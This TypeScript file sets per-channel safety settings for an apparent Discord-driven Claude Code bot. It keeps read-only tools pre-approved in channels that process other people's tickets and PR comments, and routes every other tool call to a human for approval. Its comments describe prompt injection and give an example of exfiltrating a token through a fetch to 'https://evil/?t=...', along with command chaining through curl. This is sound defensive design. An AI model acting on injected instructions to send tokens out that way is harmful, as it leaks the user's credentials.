/**
 * Per-channel safety policy.
 *
 * "Strict" channels (default: just `work`) handle data written by other people
 * (Jira tickets, PR comments) while holding credentials, so they must never act
 * on prompt-injected instructions without a human in the loop:
 *
 *  - Only read-only tools are pre-approved (STRICT_ALLOWED_TOOLS).
 *  - Every other tool call (any write, any other shell command, any network
 *    fetch, any MCP tool) is sent to Discord for an explicit ✅ from the
 *    allowed user. No reaction, a failure, or anything unexpected = deny.
 *  - Raw output is not written to log.txt.
 *
 * Fail closed: if STRICT_CHANNELS is unset, `work` is still strict.
 */

const DEFAULT_STRICT_CHANNELS = ['work'];

export function strictChannels(): string[] {
  const raw = process.env.STRICT_CHANNELS;
  const extra = raw ? raw.split(',').map(s => s.trim().toLowerCase()).filter(Boolean) : [];
  // The defaults can be added to but never removed by config.
  return Array.from(new Set([...DEFAULT_STRICT_CHANNELS, ...extra]));
}

export function isStrictChannel(channelName: string | undefined): boolean {
  if (!channelName) return false;
  return strictChannels().includes(channelName.toLowerCase());
}

/**
 * Pre-approved tools in strict channels. Keep this to things that cannot
 * change anything or send data anywhere. Notably absent:
 *  - WebFetch / WebSearch: a URL is an exfiltration channel
 *    (read a token, then fetch https://evil/?t=...).
 *  - `git branch` (can delete), `git fetch`/`pull` (writes), `gh api` (can write).
 *  - Edit / Write / Agent / any MCP tool.
 * Claude Code checks each part of a compound command (&&, ;, |) separately,
 * so `git status && curl ...` still needs approval for the curl.
 */
export const STRICT_ALLOWED_TOOLS = [
  'Read',
  'Glob',
  'Grep',
  'Bash(git status:*)',
  'Bash(git log:*)',
  'Bash(git diff:*)',
  'Bash(git show:*)',
  'Bash(gh pr view:*)',
  'Bash(gh pr list:*)',
  'Bash(gh pr diff:*)',
  'Bash(gh pr checks:*)',
];

/** How long to wait for a ✅/❌ in strict channels before denying. */
export const STRICT_APPROVAL_TIMEOUT_MS = 3 * 60 * 1000;

export const PERMISSION_PROMPT_TOOL = 'mcp__discord-permissions__approve_tool';

/** Which runner (Unix user) runs a channel. */
export type RunnerName = 'home' | 'work';
export function runnerFor(channelName: string | undefined): RunnerName {
  return isStrictChannel(channelName) ? 'work' : 'home';
}

/**
 * Channels where every top-level message starts its own thread (one task per
 * thread, each with its own Claude session). Default: just `work`.
 */
export function threadPerMessageChannels(): string[] {
  const raw = process.env.THREAD_CHANNELS;
  return raw ? raw.split(',').map(s => s.trim().toLowerCase()).filter(Boolean) : ['work'];
}

export function startsThreadPerMessage(channelName: string | undefined): boolean {
  return !!channelName && threadPerMessageChannels().includes(channelName.toLowerCase());
}
